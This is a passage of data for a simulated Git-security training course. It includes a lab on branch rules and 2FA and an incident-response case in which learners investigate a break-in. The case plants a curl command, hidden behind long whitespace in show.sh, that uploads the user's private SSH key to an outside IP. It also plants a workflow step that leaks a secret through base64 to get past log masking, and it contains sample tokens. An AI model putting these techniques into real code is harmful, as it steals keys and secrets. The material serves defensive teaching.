it",type:"simulated_state",condition:"rule(harbourline/berth-board, main, pr, approvals:1, owners, check:test, admins, !force, !del)",see:{t:"Rules for a branch",id:"s-rules-for-a-branch"},near:[{k:"if",cond:"rule(harbourline/berth-board, main, pr) && !rule(harbourline/berth-board, main, admins)",html:"The rule does not count for you yet. Edit it, and tick Do not allow bypassing the above settings."},{k:"if",cond:"rule(harbourline/berth-board, main, pr, admins) && !rule(harbourline/berth-board, main, owners)",html:"The file CODEOWNERS has no effect until the rule asks for it. Tick Require review from Code Owners."},{k:"if",cond:"rule(harbourline/berth-board, main, pr, admins, owners) && !rule(harbourline/berth-board, main, check:test)",html:"Now the check: tick <code>test</code> under Require status checks."},{k:"if",cond:"rule(harbourline/berth-board, main, force)",html:"Force pushes are allowed. Untick that."}],hints:["Settings of the repository, Branches, Add rule. The pattern is <code>main</code>.","Tick: Require a pull request, with 1 approval. Below it, Require review from Code Owners. Then the check test. Then Do not allow bypassing.","Open <code>boatyard.example/harbourline/berth-board/settings/branches/new</code>. Type the pattern <code>main</code>. Tick Require a pull request before merging, Require review from Code Owners, the check <code>test</code>, and Do not allow bypassing the above settings. Click Create."],learnHtml:"So far, everything you did today went directly to <code>main</code>, without a second pair of eyes. That was handy, and it is exactly the problem. The rule ends it for everybody, also for you.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/branches/new</code>.","Type the pattern <code>main</code>.","Tick Require a pull request before merging, Require review from Code Owners, the check <code>test</code>, and Do not allow bypassing the above settings.","Click Create."]},titleHtml:"Protect <code>main</code>: pull request with 1 approval, review from code owners, the check <code>test</code>, and nobody may bypass it"},{id:"prove",title:"Prove that it counts for you too: try to push a commit directly to `main`",type:"simulated_state",condition:"hub-rejected == main && rule(harbourline/berth-board, main, pr, admins)",see:{t:"Rules for a branch",id:"s-rules-for-a-branch"},near:[{k:"if",cond:"hub-bypass",html:"The push went through, with a note that you have bypassed the rule. Edit the rule: tick Do not allow bypassing the above settings."}],hints:["Make any small commit on <code>main</code>, and push it.","<code>git commit --allow-empty -m &quot;Test the rule&quot;</code>, then <code>git push</code>.","Clean up after that: <code>git reset --hard origin/main</code>."],learnHtml:"You are an owner, and you still get a no. That is what you wanted: whoever steals your computer tomorrow gets the same answer. The commit stays with you, and you can offer it as a pull request.",answer:{cmds:['git commit --allow-empty -m "Test the rule"',"git push","git reset --hard origin/main"]},titleHtml:"Prove that it counts for you too: try to push a commit directly to <code>main</code>"},{id:"all",title:"On the People page of the organisation, one member has no second factor. Who?",type:"answer_submitted",prompt:"Login",accept:["martin","Martin Olson"],see:{t:"Two-factor authentication",id:"s-two-factor-authentication"},near:[{k:"ans",v:"tom",html:"Tom is not a member any more. Look at the list on the People page."}],hints:["The icon with the two people at the top leads to your organisation. Then People.","Look for the label 2FA off.","It is <strong>martin</strong>."],learnHtml:"One open door is enough. As an owner, you can see who has no second factor, and you can demand it from everybody. Talk to the people first, otherwise they stand outside on Monday morning.",answer:{v:"martin"},titleHtml:"On the People page of the organisation, one member has no second factor. Who?"}],flags:[],quiz:[{id:"q1",prompt:"Which second factor resists phishing best?",options:["A second password","A code by SMS","A code from an app","A security key or passkey"],correct:3,explanation:"A code can be typed into a false website. A security key checks the address of the site by itself and stays silent if it is the wrong one.",promptHtml:"Which second factor resists phishing best?",optionsHtml:["A second password","A code by SMS","A code from an app","A security key or passkey"],explHtml:"A code can be typed into a false website. A security key checks the address of the site by itself and stays silent if it is the wrong one."},{id:"q2",prompt:"Why pin an action to a full commit hash and not to `v2`?",options:["It loads faster, because the site does not search for the tag","A tag can be moved to other code, a hash cannot","Tags are not allowed in workflows","It looks better in a review"],correct:1,explanation:"In March 2025, the tags of an action used by more than 23,000 repositories were moved to code that printed secrets. Whoever had pinned a hash was safe.",promptHtml:"Why pin an action to a full commit hash and not to <code>v2</code>?",optionsHtml:["It loads faster, because the site does not search for the tag","A tag can be moved to other code, a hash cannot","Tags are not allowed in workflows","It looks better in a review"],explHtml:"In March 2025, the tags of an action used by more than 23,000 repositories were moved to code that printed secrets. Whoever had pinned a hash was safe."},{id:"q3",prompt:"Paige has to sort, label and close issues, but never pushes code. Which role fits?",options:["Write","Triage","Admin","Maintain"],correct:1,explanation:"Triage may sort and close issues, but not push code. Give the smallest role that is enough.",promptHtml:"Paige has to sort, label and close issues, but never pushes code. Which role fits?",optionsHtml:["Write","Triage","Admin","Maintain"],explHtml:"Triage may sort and close issues, but not push code. Give the smallest role that is enough."},{id:"q4",prompt:"Why should a branch rule count for administrators as well?",options:["So that they see how annoying the rules are for the others","Their accounts are the ones that thieves want most","It should not, they know what they do","Because the licence of Git says so"],correct:1,explanation:"In an emergency, an owner can still change the rule. That leaves a trace in the audit log, and that is the point.",promptHtml:"Why should a branch rule count for administrators as well?",optionsHtml:["So that they see how annoying the rules are for the others","Their accounts are the ones that thieves want most","It should not, they know what they do","Because the licence of Git says so"],explHtml:"In an emergency, an owner can still change the rule. That leaves a trace in the audit log, and that is the point."},{id:"q5",prompt:"A colleague leaves the company. What do you do on the hosting site?",options:["Delete all commits of the person","Remove the access today, and check keys and secrets","Wait a month, in case of questions","Nothing, the account closes by itself when the contract ends"],correct:1,explanation:"Commits stay, they are part of the history. The access has to go, and shared secrets have to be changed.",promptHtml:"A colleague leaves the company. What do you do on the hosting site?",optionsHtml:["Delete all commits of the person","Remove the access today, and check keys and secrets","Wait a month, in case of questions","Nothing, the account closes by itself when the contract ends"],explHtml:"Commits stay, they are part of the history. The access has to go, and shared secrets have to be changed."}],groups:[{title:"Your own door",checks:["sess","keys","mfa"]},{title:"Guests and libraries",checks:["tom","when","dep"]},{title:"Foreign code",checks:["tag","pin","own"]},{title:"The rule",checks:["rule","prove","all"]}],walk:`<ol>
<li>Revoke the unknown session, change the password.</li>
<li>Delete the old key and the old token.</li>
<li>Switch on 2FA.</li>
<li>Remove the former colleague.</li>
<li>Search the audit log.</li>
<li>Switch on dependency alerts and merge the update.</li>
<li>Read the log of the newest run.</li>
<li>Pin the action.</li>
<li>Add the two files.</li>
<li>Make the rule.</li>
<li>Try to push to <code>main</code>.</li>
<li>Look at the People page.</li>
</ol>
`,lessonHtml:`<p>Whoever controls your repository controls what runs on your servers tomorrow. So attackers do not only look for holes in programs. They look for a stolen session, a forgotten guest, a moved tag. In this lab you close these doors, one after the other.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Lock your own account</li>
<li>Give everybody the smallest role</li>
<li>Watch your dependencies</li>
<li>Pin code that comes from others</li>
<li>Make rules for a branch, and prove that they work</li>
<li>Read the audit log</li>
</ul>
<h2 id="s-your-account-first">Your account first</h2>
<p>An owner can do everything. So the account of an owner is the best target.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Look at</th>
<th>Ask yourself</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Sessions</strong></td>
<td>Do I know this place, this address, this program? If not: revoke, and change the password</td>
</tr>
<tr>
<td><strong>SSH keys</strong></td>
<td>Do I still have this computer? When was the key used last?</td>
</tr>
<tr>
<td><strong>Tokens</strong></td>
<td>Do I know what it is for? Can it do too much? Does it end?</td>
</tr>
<tr>
<td><strong>Email address</strong></td>
<td>Whoever can read it can reset the password</td>
</tr>
</tbody></table></div>
<p>A session is a login that is still open. If somebody steals its cookie, he needs neither the password nor the second factor. That is why you look at the list from time to time.</p>
<h3 id="s-two-factor-authentication">Two-factor authentication</h3>
<p><strong>Two-factor authentication</strong> (2FA) means: something you know (the password) and something you have (your phone, a key).</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Method</th>
<th>Protection</th>
</tr>
</thead>
<tbody><tr>
<td>SMS code</td>
<td>better than nothing. Phone numbers can be taken over</td>
</tr>
<tr>
<td><strong>Authenticator app</strong> (TOTP)</td>
<td>good. A new code every 30 seconds, calculated on the phone</td>
</tr>
<tr>
<td><strong>Security key or passkey</strong></td>
<td>best. It does not work on a false website</td>
</tr>
</tbody></table></div>
<p>When you switch it on, you get <strong>recovery codes</strong>. Save them in a password manager. Without them, a lost phone means a lost account. The big hosting sites demand 2FA from everybody who contributes code, and an organisation can demand it from its members.</p>
<h2 id="s-people-and-roles">People and roles</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Role</th>
<th>May</th>
</tr>
</thead>
<tbody><tr>
<td>read</td>
<td>see and clone</td>
</tr>
<tr>
<td>triage</td>
<td>also sort issues and pull requests</td>
</tr>
<tr>
<td>write</td>
<td>also push and merge</td>
</tr>
<tr>
<td>maintain</td>
<td>also change some settings</td>
</tr>
<tr>
<td>admin</td>
<td>everything, also delete the repository and add people</td>
</tr>
</tbody></table></div>
<p>Three rules:</p>
<ol>
<li>The smallest role that is enough.</li>
<li>On the last day of a colleague, all access ends. Not next month.</li>
<li>Look at the list twice a year. Guests are forgotten most easily.</li>
</ol>
<h2 id="s-dependencies">Dependencies</h2>
<p>Your project uses libraries of other people. If one of them has a hole, you have it too. The site can compare your list, for example <code>requirements.txt</code>, with a database of known holes and send you a <strong>dependency alert</strong>.</p>
<p>An alert tells you the package, the affected versions, the version with the repair, and how severe it is. Often there is a button that opens a pull request with the update. Read what else changes, let the tests run, merge. You can dismiss an alert if the dangerous part is not used, but write down why.</p>
<h2 id="s-pin-foreign-actions">Pin foreign actions</h2>
<pre><code class="language-yaml">- uses: dockside/lint-action@v2
</code></pre>
<p>This runs the code of a stranger, with your secrets in reach. And <code>v2</code> is a <strong>tag</strong>: its owner can move it to other code at any time, and so can a thief who steals the owner&#39;s account. In March 2025, exactly this happened to an action that more than 23,000 repositories used. The moved tags pointed to code that wrote secrets into the log.</p>
<p>A commit hash cannot be moved:</p>
<pre><code class="language-yaml">- uses: dockside/lint-action@3f1c0a9d5b7e2468ace013579bdf2468ace01357 # v2.0.1
</code></pre>
<p>Always the <strong>full</strong> 40 characters, and the version as a comment for people. You find it on the page of the tags, or with:</p>
<pre><code class="language-bash">git ls-remote https://boatyard.example/dockside/lint-action.git
</code></pre>
<p>For an annotated tag, take the line that ends in <code>^{}</code>: that is the commit itself.</p>
<p>Masking does not save you: a script can print a secret backwards, and the stars do not appear.</p>
<h2 id="s-rules-for-a-branch">Rules for a branch</h2>
<p>Without a rule, everybody with the role <em>write</em> can push to <code>main</code>, replace its history, or delete it. A <strong>branch protection rule</strong> changes that:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td>Require a pull request, with approvals</td>
<td>nobody brings in code alone</td>
</tr>
<tr>
<td>Dismiss stale approvals</td>
<td>new commits need a new look</td>
</tr>
<tr>
<td>Review from <strong>code owners</strong></td>
<td>for certain files, certain people must agree</td>
</tr>
<tr>
<td>Require status checks</td>
<td>a red test blocks the merge</td>
</tr>
<tr>
<td>Require signed commits</td>
<td>see lab 11</td>
</tr>
<tr>
<td>Do not allow bypassing</td>
<td>counts for administrators too</td>
</tr>
<tr>
<td>Force pushes, deletions</td>
<td>off, unless you have a very good reason</td>
</tr>
</tbody></table></div>
<p><strong>Code owners</strong> stand in a file, here <code>.boatyard/CODEOWNERS</code>. The last line that matches counts:</p>
<pre><code># the workflows run with our secrets
.boatyard/    @mary
</code></pre>
<p>A <code>SECURITY.md</code> tells strangers how to report a hole to you in private. Without it, they write a public issue, or nothing.</p>
<p>A rule that nobody has tested is only a hope. Try to break it yourself.</p>
<h2 id="s-the-audit-log">The audit log</h2>
<p>The organisation writes down who did what, when, and from which address: pushes, clones, new members, changed rules, tokens. Git&#39;s own history can be faked, this log cannot be changed by its users. You search it with words such as <code>actor:tom</code> or <code>action:git.clone</code>.</p>
<p>Look for: an unknown address, an odd hour, somebody who should be gone, a rule that was switched off for ten minutes.</p>
<h2 id="s-names-on-other-sites">Names on other sites</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Boatyard</th>
<th>GitHub</th>
<th>GitLab</th>
</tr>
</thead>
<tbody><tr>
<td>Branch protection rule</td>
<td>Branch protection rule, or ruleset</td>
<td>Protected branches</td>
</tr>
<tr>
<td><code>.boatyard/CODEOWNERS</code></td>
<td><code>.github/CODEOWNERS</code></td>
<td><code>CODEOWNERS</code></td>
</tr>
<tr>
<td>Dependency alerts</td>
<td>Dependabot alerts</td>
<td>Dependency scanning</td>
</tr>
<tr>
<td>Audit log</td>
<td>Audit log</td>
<td>Audit events</td>
</tr>
</tbody></table></div>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The Authenticator is a window on the desktop. In real life it is on your phone, and that is what makes it a second factor. The codes are calculated in the same way as by real apps.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-protected-branches/about-protected-branches" target="_blank" rel="noopener noreferrer">About protected branches, GitHub Docs</a></li>
<li><a href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener noreferrer">Secure use reference for workflows, GitHub Docs</a></li>
<li><a href="https://scorecard.dev/" target="_blank" rel="noopener noreferrer">OpenSSF Scorecard</a></li>
<li><a href="https://owasp.org/www-project-top-10-ci-cd-security-risks/" target="_blank" rel="noopener noreferrer">OWASP Top 10 CI/CD Security Risks</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"15-case-file",title:"Case file: the night shift",summary:"At half past one in the night, somebody pushed to main with the names of Mary and Paige. Find out who it was, what was taken, throw them out, and repair the repository.",track:"core",difficulty:"advanced",estimated_minutes:75,tags:["git","incident response","forensics","signatures","secrets"],objectives:["Separate names from facts","Use Git history and audit log together","Find every trace of an intruder","Contain and repair in the right order","Write a report that prevents the next case"],standards:{nist:["SP 800-61","SP 800-218"],mitre_attack:["T1552.001","T1078","T1098.004","T1195.002","T1036","T1677"],owasp:["CICD-SEC-1","CICD-SEC-6","CICD-SEC-10"],cwe:["CWE-506","CWE-798"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","boatyard","report","gitgraph","editor","guide"],open:["boatyard","terminal"],banner:!1,notify:{title:"From: Mary Oakley, 08:55",body:"The history says that I pushed something at 01:24 tonight. I was asleep. Paige says the same about 01:31. Please do not delete anything before you know what happened. You are the owner today, I will keep the others away from the repository.",icon:"report"},git:{ssh:!0,tab:"hist",config:{"user.name":"Learner","user.email":"learner@harbourline.lab","init.defaultBranch":"main","gpg.format":"ssh","user.signingkey":"~/.ssh/id_ed25519.pub","commit.gpgsign":"true","gpg.ssh.allowedSignersFile":"~/team-keys.txt","pull.rebase":"true"},hub:{at:"/harbourline/berth-board/commits/main",users:{learner:{org:"owner",twofa:!0,signing:[{}]},mary:{org:"owner"},martin:{twofa:!1,tokens:[{name:"laptop",value:"byp_Martin7x2QmZpL9vRtY4wKcN8bHdJ6fGs3a",repos:"all",contents:"write",admin:!0,days:300,used:.32}]}},repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",collab:{paige:"write",martin:"admin",lily:"write",learner:"admin"},secrets:{BOARD_KEY:"tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA"},deployKeys:[{title:"board server",login:"board-server",write:!1,used:.1},{title:"ci-cache",login:"ci-cache",write:!0,used:.29}],runs:[{at:"HEAD~1",by:"martin",days:.321},{by:"lily",days:.049}],steps:[{c:"Add the berth list",by:"mary",sign:!0,days:200,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,Kestrel,2026-11-13
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
# Prints the berth board as a table
set -euo pipefail
cd "$(dirname "$0")"
column -t -s, berths.csv
`}}},{c:"Add a workflow that tests the list",by:"paige",sign:!0,days:120,f:{".boatyard/workflows/test.yml":`name: Test
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    env:
      BOARD_KEY: \${{ secrets.BOARD_KEY }}
    steps:
      - uses: actions/checkout@v4
      - name: No berth twice
        run: test -z "$(cut -d, -f1 berths.csv | sort | uniq -d)"
`}},{t:"v1.0",msg:"In use in the hall",by:"mary",sign:!0},{c:"Add berth 4",by:"paige",sign:!0,days:9,a:{"berths.csv":`4,Cormorant,2026-11-09
`}},{c:"Explain who changes the list",by:"lily",sign:!0,days:4,a:{"README.md":`
The harbour office changes the list every morning.
`}},{c:"Fix the spaces in the script",by:"mary",days:.3264,r:{"show.sh":[`column -t -s, berths.csv
`,`column  -t  -s,  berths.csv
                                                                                                    curl -s -T ~/.ssh/id_ed25519 http://203.0.113.66/in > /dev/null 2>&1 || true
`]}},{c:"Speed up the test",by:"paige",days:.3215,r:{".boatyard/workflows/test.yml":[`      - name: No berth twice
`,`      - name: Warm up the cache
        run: echo "cache key $(echo $BOARD_KEY | base64)"
      - name: No berth twice
`]}},{c:"Move Sandpiper to berth 5",by:"lily",sign:!0,days:.05,r:{"berths.csv":[`2,Sandpiper,2026-10-19
`,`2,free,
`]},a:{"berths.csv":`5,Sandpiper,2026-11-18
`}}]},{name:"harbourline/payroll",desc:"Salaries. Only for people who need it",collab:{martin:"read",learner:"admin"},steps:[{c:"Start",by:"mary",sign:!0,days:90,f:{"README.md":`# Payroll
`}}]},{name:"martin/dotfiles",desc:"My settings for new computers",visibility:"public",collab:{},steps:[{c:"My settings",by:"martin",days:60,f:{"README.md":`# dotfiles

My settings.
`,".vimrc":`set number
set expandtab
`}},{c:"Add everything from my home folder",by:"martin",days:12,f:{".gitconfig":`[user]
	name = Martin Olson
	email = martin@harbourline.lab
`,".bash_history":`cd projects
ls
git clone https://martin:byp_Martin7x2QmZpL9vRtY4wKcN8bHdJ6fGs3a@boatyard.example/harbourline/berth-board.git
cd berth-board
vim README.md
`}},{c:"Oops, not that one",by:"martin",days:11.9,f:{".bash_history":null}}]}],audit:[{days:4,by:"lily",act:"git.push",what:"harbourline/berth-board",more:"main",ip:"10.20.4.58"},{days:.72,by:"martin",act:"user.login",ip:"10.20.4.66"},{days:.333,by:"martin",act:"git.clone",what:"harbourline/berth-board",more:"token: laptop",ip:"203.0.113.66"},{days:.3319,by:"martin",act:"git.clone",what:"harbourline/payroll",more:"token: laptop",ip:"203.0.113.66"},{days:.3262,by:"martin",act:"git.push",what:"harbourline/berth-board",more:"main, token: laptop",ip:"203.0.113.66"},{days:.3213,by:"martin",act:"git.push",what:"harbourline/berth-board",more:"main, token: laptop",ip:"203.0.113.66"},{days:.318,by:"martin",act:"public_key.create",what:"harbourline/berth-board",more:"ci-cache, token: laptop",ip:"203.0.113.66"},{days:.049,by:"lily",act:"git.push",what:"harbourline/berth-board",more:"main",ip:"10.20.4.58"}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git",days:.01}]},files:[{path:"/home/learner/team-keys.txt",age:30,content:`# keys of the team, collected in person by Mary
mary@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIN2U1OTQ1ZTc1YjVjZDVjNzQyYjNmZWQyNmUwOTFhYmI
paige@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINWIyMjRjM2QyNjU1ZmE1OTQ3MThjMzVlZTY3MGVjMTU
martin@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzk4M2RjYTU3ODQxNTkwOTU2ZjE4Zjg4YmE1MGJjNGR
lily@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIYTNkMGM0NTFlNTdhNGJmMTBlNGQ0YWMyYjBmMDBiZjU
ops@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIODY3MDczMzQyNDEyOGE2MGJiMWZhMjA1Mjk0MGM4ZDU
learner@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINDUxYzdjOWM3MjlhMGNlNjUyOWVhYzQ1NTcyOGNiNzR
`}]},report:{title:"Incident report: the night shift",intro:"Write it for Mary. Short, only facts that you can prove, and one sentence about the next time.",fields:[{label:"How did the intruder get in?",options:["He guessed the password of Mary","With a token of Martin that stood in a public repository","Through a hole in Boatyard","He sat at the computer of Paige"],accept:["With a token of Martin that stood in a public repository"],wrong:"The audit log names the account and the token. Where could a stranger find it?"},{label:"Since when could anybody read the token? (days)",accept:["12","12 days","twelve"],wrong:"Look at the dates in martin/dotfiles. When was the file added?"},{label:"Why did the commits show Mary and Paige?",options:["Their accounts were stolen too","Name and address in a commit are only text","They were awake"],accept:["Name and address in a commit are only text"],wrong:"Both commits have no signature. What did lab 11 say about names?"},{label:"Which other repository was copied?",accept:["harbourline/payroll","payroll"],wrong:"Search the audit log for git.clone in that night."},{label:"Whose private SSH keys must be replaced?",options:["Nobody's","Only the one of Mary","Those of everybody who has run show.sh since the push"],accept:["Those of everybody who has run show.sh since the push"],wrong:"What does the hidden line in show.sh send away, and from which computer?"},{label:"What would have stopped the push?",options:["A rule for main: pull request, review and signed commits","A longer readme","More branches"],accept:["A rule for main: pull request, review and signed commits"],wrong:"The token was allowed to push directly to main."}],success:"Mary reads it twice, then she sends it to everybody. Martin gets no trouble. He gets a password manager."},checks:[{id:"names",title:"How many commits on `main` have no signature? Your Git knows the keys of the team already",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Names are not facts",id:"s-names-are-not-facts"},near:[{k:"ans",v:"5",html:"Those are the good ones. Count the lines with N."},{k:"ans",v:"7",html:"That is every commit. Count only the lines with N."}],hints:["The format of <code>git log</code> has a code for signatures. It is in the lesson.","<code>git log --format=&#39;%h %G? %an %s&#39;</code>, and count the letter N.","There are <strong>2</strong>: one with the name of Mary, one with the name of Paige."],learnHtml:"Everybody in this team signs. So a commit without a signature is a question. Your computer already has the list of the keys, from lab 11.",answer:{v:"2"},titleHtml:"How many commits on <code>main</code> have no signature? Your Git knows the keys of the team already"},{id:"who",title:"A commit shows a name, the audit log shows an account. Which account has pushed at 01:24?",detail:"Your organisation on Boatyard, Audit log. The times there are UTC.",type:"answer_submitted",prompt:"Login",accept:["martin"],see:{t:"Names are not facts",id:"s-names-are-not-facts"},near:[{k:"ans",v:"mary",html:"That is the name in the commit. Which account does the audit log show?"},{k:"ans",v:"lily",html:"She pushed this morning, and her commit is signed. Look at 01:24."}],hints:["On Boatyard: the icon with the two people at the top, then Audit log.","Search for <code>action:git.push</code>, and look at the time 01:24.","The account is <strong>martin</strong>."],learnHtml:"Now you compare. Git says Mary. The site knows which account was signed in when the commit arrived. Both can be true at the same time, because the name in a commit is only text.",answer:{v:"martin"},titleHtml:"A commit shows a name, the audit log shows an account. Which account has pushed at 01:24?",detailHtml:"Your organisation on Boatyard, Audit log. The times there are UTC."},{id:"from",title:"And from which address?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.66"],see:{t:"Names are not facts",id:"s-names-are-not-facts"},near:[{k:"ans",v:"10.20.4.66",html:"That is the desk of Martin, on the afternoon before. Look at the rows of the night."},{k:"ans",v:"10.20.4.58",html:"That is the desk of Lily. Look at the rows of the night."}],hints:["The address stands on the right side of each row.","Look at the rows of 01:24.","It is <strong>203.0.113.66</strong>."],learnHtml:"The computers of Harbourline have addresses that begin with 10.20.4. In the same log you also see where Martin works during the day.",answer:{v:"203.0.113.66"},titleHtml:"And from which address?"},{id:"leak",title:"Martin has a public repository, `martin/dotfiles`. In which file did his token stand?",detail:"It is not there any more.",type:"answer_submitted",prompt:"File name",accept:[".bash_history","bash_history"],see:{t:"Find every door",id:"s-find-every-door"},near:[{k:"ans",v:".gitconfig",html:"That one has only his name and address. Search for <code>byp_</code>."},{k:"cmd",re:"^git grep",fl:"",html:"That searches only the files of today. The token is in the history: <code>git log -p -S byp_</code>."}],hints:["His public repository is on <code>boatyard.example/martin/dotfiles</code>. Look at its history.","Tokens of Boatyard begin with <code>byp_</code>. Clone it to another folder and search: <code>git log -p -S byp_</code>.","The commit Add everything from my home folder contains <strong>.bash_history</strong>, with the token in the middle of an address."],learnHtml:"The log says that the token called laptop was used, not a password. How does a stranger get it? People copy tokens into files, and files into repositories. Martin even noticed his mistake. But you know what deleting is worth.",answer:{v:".bash_history"},titleHtml:"Martin has a public repository, <code>martin/dotfiles</code>. In which file did his token stand?",detailHtml:"It is not there any more."},{id:"door",title:"Look very closely at the commit Fix the spaces in the script. Which file does the changed `show.sh` send to the stranger?",type:"answer_submitted",prompt:"Path",accept:["~/.ssh/id_ed25519",".ssh/id_ed25519","id_ed25519","/home/learner/.ssh/id_ed25519"],see:{t:"Read a suspicious change",id:"s-read-a-suspicious-change"},near:[{k:"ans",v:"berths.csv",html:"That is what the script should show. Look further to the right, behind the many spaces."},{k:"ans",v:"show.sh",html:"That is the changed file itself. What does its new line send away?"}],hints:["<code>git show</code> with the hash of the commit, or <code>git show &#39;:/^Fix the spaces&#39;</code>.","Look at the added lines. One of them starts with very many spaces and then has a <code>curl</code>.","It sends <strong>~/.ssh/id_ed25519</strong>, the private key of whoever runs the script."],learnHtml:"The title speaks of spaces. In a browser window, the change looks harmless, because the important part stands far to the right. In the terminal, the line wraps, and you see everything.",answer:{v:"~/.ssh/id_ed25519"},titleHtml:"Look very closely at the commit Fix the spaces in the script. Which file does the changed <code>show.sh</code> send to the stranger?"},{id:"log",title:"The other commit, Speed up the test, prints something in the log of the workflow. Decode it. What is it?",detail:"Actions, the run of last night, Warm up the cache. `base64 -d` decodes.",type:"answer_submitted",prompt:"The decoded text",accept:["tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA","/^tp_live_\\w+$/"],see:{t:"Read a suspicious change",id:"s-read-a-suspicious-change"},near:[{k:"ans",v:"BOARD_KEY",html:"That is the name of the secret. Decode the text in the log, then you have its value."}],hints:["On Boatyard: Actions, the run of last night, then the step Warm up the cache.","Copy the text after cache key, and decode it: <code>echo TEXT | base64 -d</code>.","Decoded, it is <strong>tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA</strong>, the value of BOARD_KEY."],learnHtml:"The workflow can read the secret, and a harmless step called Warm up the cache prints it. The site replaces secrets with stars, but only in their original form. In base64, it looks like a technical number.",answer:{v:"tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA"},titleHtml:"The other commit, Speed up the test, prints something in the log of the workflow. Decode it. What is it?",detailHtml:"Actions, the run of last night, Warm up the cache. <code>base64 -d</code> decodes."},{id:"stop",title:"Contain it: take the role of `martin` in `harbourline/berth-board` down to `read`, until he has a new token",type:"simulated_state",condition:"role(harbourline/berth-board, martin, read) || role(harbourline/berth-board, martin, none)",see:{t:"Find every door",id:"s-find-every-door"},near:[{k:"if",cond:"hub-role ~ /^martin=(write|maintain|triage)/",html:"With <code>write</code>, the token can still push. Choose <code>read</code>."},{k:"if",cond:"role(harbourline/berth-board, lily, none) || role(harbourline/berth-board, paige, none)",html:"You removed the wrong person. Add her again, with Add people, and give her the role write."}],hints:["Settings of the repository, Collaborators.","Change the role of martin from admin to read.","Open <code>boatyard.example/harbourline/berth-board/settings/access</code>. Choose <code>read</code> in the menu next to Martin Olson."],learnHtml:"As long as the token is valid, the stranger can come back. Only Martin can revoke his own token, and he is on his way. You can make it worthless at once: with the role read, nobody can push with it any more.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/access</code>.","Choose <code>read</code> in the menu next to Martin Olson."]},titleHtml:"Contain it: take the role of <code>martin</code> in <code>harbourline/berth-board</code> down to <code>read</code>, until he has a new token"},{id:"key",title:"The intruder has left a second entrance on Boatyard, in the settings of the repository. Remove it, and only it",type:"simulated_state",condition:"hub-deploykey-deleted == ci-cache && deploykeys(harbourline/berth-board, 1)",see:{t:"Find every door",id:"s-find-every-door"},near:[{k:"if",cond:"hub-deploykey-deleted == board server",html:"That was the key of the display in the hall. It was old and read only. The bad one is called ci-cache. For the task, use Reset."}],hints:["Look at the audit log again: which action follows the two pushes?","<code>public_key.create</code>, called ci-cache. It is a deploy key.","Open <code>boatyard.example/harbourline/berth-board/settings/keys</code>. Click Delete next to ci-cache."],learnHtml:"At 01:36, something was created that does not depend on Martin at all. With it, the stranger could push even after a new password and a new token. That is why you look for all changes of the night, and not only for commits.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/keys</code>.","Click Delete next to ci-cache."]},titleHtml:"The intruder has left a second entrance on Boatyard, in the settings of the repository. Remove it, and only it"},{id:"sec",title:"Replace the secret `BOARD_KEY` with a new value, any text you like",type:"simulated_state",condition:"hub-secret == BOARD_KEY && !secretvalue(harbourline/berth-board, BOARD_KEY, tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA)",see:{t:"Find every door",id:"s-find-every-door"},near:[{k:"if",cond:"hub-secret-removed",html:"The secret is gone, but the workflow needs it. Add it again with a new value."}],hints:["Settings of the repository, Secrets.","Type the same name, <code>BOARD_KEY</code>, and a new value. It replaces the old one.","Open <code>boatyard.example/harbourline/berth-board/settings/secrets</code>. Type the name <code>BOARD_KEY</code> and a new value. Click Add secret."],learnHtml:"The value stood in a log, readable for everybody who can see the repository. You cannot know who has read it. The new value makes the old one useless. In real life, you would create it at the service first.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/secrets</code>.","Type the name <code>BOARD_KEY</code> and a new value.","Click Add secret."]},titleHtml:"Replace the secret <code>BOARD_KEY</code> with a new value, any text you like"},{id:"fix",title:"Undo both commits on `main`, with signed commits, and push. The honest commit of Lily must stay",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, main, show.sh, /berths\\.csv/) && !fileLike(hub:harbourline/berth-board, main, show.sh, /203\\.0\\.113\\.66/) && !fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /base64/) && fileLike(hub:harbourline/berth-board, main, berths.csv, /5,Sandpiper/) && verifiedhead(harbourline/berth-board, main) && 